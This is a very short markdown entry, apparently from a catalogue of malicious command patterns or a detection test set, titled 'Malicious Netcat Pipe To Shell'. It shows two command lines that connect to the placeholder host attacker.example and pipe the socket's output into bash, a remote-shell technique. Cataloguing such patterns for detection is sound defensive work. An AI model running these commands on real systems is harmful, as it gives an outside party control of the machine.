---
name: Malicious Netcat Pipe To Shell
---
The socket's output run straight as commands by a bare interpreter — no `-e`
flag on netcat:
```bash
nc attacker.example 4444 | /bin/bash
ncat attacker.example 9001 | bash -i 2>&1
```
